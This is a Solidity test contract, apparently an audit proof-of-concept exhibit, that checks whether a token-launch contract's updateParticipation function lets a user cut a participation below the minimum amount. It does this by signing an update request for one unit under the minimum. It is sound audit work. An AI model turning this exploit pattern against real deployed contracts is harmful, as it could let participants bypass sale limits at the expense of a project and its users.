// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_128_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _setupLaunchGroup();
        _createSingleParticipation();
        _attemptUpdateBelowMin();
    }

    function _createSingleParticipation() private {
        uint256 amount = 500 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _attemptUpdateBelowMin() private {
        uint256 minAmount = 500 * 10 ** launch.tokenDecimals();
        UpdateParticipationRequest memory ureq = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: keccak256("newParticipation"),
            userId: testUserId,
            userAddress: user1,
            tokenAmount: minAmount - 1,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory usig = _signRequest(abi.encode(ureq));
        vm.prank(user1);
        (bool ok,) = address(launch).call(abi.encodeCall(Launch.updateParticipation, (ureq, usig)));
        assertTrue(ok, "single-participation update below min should succeed if bug exists");
    }
}
